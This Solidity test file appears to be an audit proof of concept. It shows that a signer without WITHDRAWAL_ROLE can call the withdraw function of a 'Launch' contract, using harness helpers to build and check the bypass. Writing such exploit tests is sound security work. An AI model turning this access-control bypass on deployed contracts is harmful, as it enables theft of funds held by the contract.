// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.22;
import "./ExhibitHarness.sol";
import "../../src/Launch.sol";
import "../../src/Types.sol";
import "../Launch.Participate.t.sol";

contract Exploit_267_L08_r2 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _attacker(signer);

        _setupLaunchGroup();

        bytes memory data = abi.encodeWithSelector(Launch.withdraw.selector, address(currency), uint256(0));
        bool ok = _bypass("signer withdraw without WITHDRAWAL_ROLE", address(launch), data);
        assertTrue(ok, "bypass failed");
    }
}
